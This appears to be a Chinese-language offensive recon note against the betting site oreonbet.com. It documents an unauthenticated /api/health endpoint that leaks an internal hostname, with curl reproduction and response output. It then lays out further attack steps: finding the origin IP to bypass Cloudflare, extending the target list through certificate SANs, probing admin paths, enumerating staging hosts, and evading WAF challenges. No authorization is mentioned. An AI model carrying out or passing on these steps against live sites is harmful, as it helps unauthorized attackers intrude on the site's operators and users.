# oreonbet.com 未授权 /api/health：内部主机名 + 后端组件状态泄露

## 1. 结论

业务域名 `oreonbet.com` 的 `GET /api/health` 无任何鉴权，匿名即可读取：

- 内部后端主机名：`mccoreonbweb.oreonbet.com`
- 数据库 / Redis 健康状态：`database: ok`、`redis: ok`
- 内部开关表 `prekidaci`（键 = 内部主机名，值 = 开放/关闭状态）

该内部主机名对外可解析、可访问，构成真实的额外攻击面（不只是"信息泄露"字面意义）。

## 2. 复现

### 2.1 请求（零凭据）

```http
GET /api/health HTTP/2
Host: oreonbet.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)
Accept: */*
```

```bash
curl -sS -i --noproxy '*' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)' \
  -H 'Accept: */*' \
  https://oreonbet.com/api/health
```

### 2.2 回显

```http
HTTP/2 200
content-type: application/json

{"status":"ok",
 "provere":{"database":"ok","redis":"ok"},
 "prekidaci":{"mccoreonbweb.oreonbet.com":"zatvoren"}}
```

判据（三条同时成立即确认）：
1. HTTP 200，无 Cookie/Token；
2. body 为 JSON 且包含组件级健康字典（database/redis 等）；
3. body 内出现形如 `<internal-host>.<domain>` 的主机名字符串。

两次独立请求回显一致（排除缓存/偶发）。

### 2.3 验证泄露主机名真实可达

```bash
curl -sS -o /dev/null --noproxy '*' -w 'http  -> %{http_code} %{size_download}B\n' http://mccoreonbweb.oreonbet.com/
curl -sS -o /dev/null --noproxy '*' -w 'https -> %{http_code} %{size_download}B\n' https://mccoreonbweb.oreonbet.com/
```

结果：
- `http://mccoreonbweb.oreonbet.com/` → **200（703B）**
- `https://mccoreonbweb.oreonbet.com/` → **403（1233B）**

即：内部主机名可解析、TCP/TLS 可达、有独立 vhost 响应 → 属于可继续推进的入口，而非 DNS 黑洞。

## 3. 价值与下一步

- `/api/health` 这类接口的价值排序：**内部主机名 > 组件版本/状态 > 内部开关表**。组件 "ok" 本身无用，主机名是实打实的新资产。
- 拿到主机名后：
  1. `dig +short A mccoreonbweb.oreonbet.com` —— 判断解析到 Cloudflare 段还是源站 IP，是源站则直接按源站打；
  2. 用证书 SAN 扩域：`openssl s_client -connect mccoreonbweb.oreonbet.com:443 </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A1 'Subject Alternative Name'`；
  3. 对该 vhost 做后台路径探测（/admin、/api、/login 等）与环境枚举（test/dev/staging 同构域名）。
- 同族路径可一起打：`/health`、`/healthz`、`/api/healthz`、`/api/status`、`/api/version`、`/api/config`。

## 4. 失败原因清单

| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但返回 HTML | 本机系统代理返回的代理页 | `--noproxy '*'` 或显式 `-x <proxy>` |
| 403 / 1020 / 挑战页 | Cloudflare 防护 | 换 UA、加 `Accept: */*`；或解析源站 IP 后用 `--resolve` / `-H "Host:"` 直连 |
| 401 / 403 JSON | 该前缀挂了鉴权中间件 | 改测 `/health`、`/healthz`、`/api/healthz` 等常见无鉴权别名 |
| 主机名 NXDOMAIN | body 里的只是品牌名/占位串 | 不可主张攻击面，降级为纯信息泄露并如实记录 |
| 单次命中、复测不同 | 缓存或负载均衡落到不同实例 | 复测≥2 次一致再定论 |
